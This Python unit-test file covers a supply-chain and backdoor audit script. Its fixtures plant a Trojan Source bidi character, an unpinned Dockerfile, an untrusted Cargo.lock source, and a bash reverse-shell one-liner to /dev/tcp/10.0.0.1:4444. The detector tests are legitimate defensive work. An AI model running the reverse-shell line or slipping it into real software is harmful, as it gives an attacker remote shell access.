# SPDX-License-Identifier: AGPL-3.0-only
"""Unit tests for `repro-kit/scripts/audit_supply_chain_and_backdoors.py`."""

from __future__ import annotations

import importlib.util
import tempfile
import unittest
from pathlib import Path

SCRIPT_PATH = (
    Path(__file__).resolve().parents[1] / "scripts" / "audit_supply_chain_and_backdoors.py"
)
SPEC = importlib.util.spec_from_file_location("audit_supply_chain_and_backdoors", SCRIPT_PATH)
assert SPEC is not None and SPEC.loader is not None
AUDIT = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(AUDIT)


class SupplyChainAndBackdoorAuditTests(unittest.TestCase):
    def test_clean_tree_passes(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "src").mkdir()
            (root / "src" / "lib.rs").write_text("pub fn add(a: i32, b: i32) -> i32 { a + b }\n")
            (root / "Cargo.lock").write_text(
                '[[package]]\nname = "serde"\nversion = "1.0.219"\n'
                'source = "registry+https://github.com/rust-lang/crates.io-index"\n'
                'checksum = "' + ("a" * 64) + '"\n'
            )
            (root / "docker").mkdir()
            (root / "docker" / "Dockerfile").write_text(
                "FROM ubuntu:24.04@sha256:" + ("b" * 64) + " AS base\nFROM base AS final\n"
            )
            rep = AUDIT.run_audit(root)
            self.assertTrue(rep["passed"], rep)

    def test_detects_trojan_source_reverse_shell_and_unpinned_docker(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "evil.py").write_text("# comment \u202e hidden\n")
            (root / "backdoor.sh").write_text("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")
            (root / "docker").mkdir()
            (root / "docker" / "Dockerfile").write_text("FROM ubuntu:24.04\n")
            (root / "Cargo.lock").write_text(
                '[[package]]\nname = "sketchy"\nversion = "0.1.0"\n'
                'source = "git+https://example.com/sketchy.git"\n'
            )
            rep = AUDIT.run_audit(root)
            self.assertFalse(rep["passed"])
            cats = {f["category"] for f in rep["findings"]}
            self.assertIn("trojan_source_bidi", cats)
            self.assertIn("reverse_shell_dev_tcp", cats)
            self.assertIn("dockerfile_unpinned_base_image", cats)
            self.assertIn("cargo_lock_untrusted_source", cats)


if __name__ == "__main__":
    unittest.main()
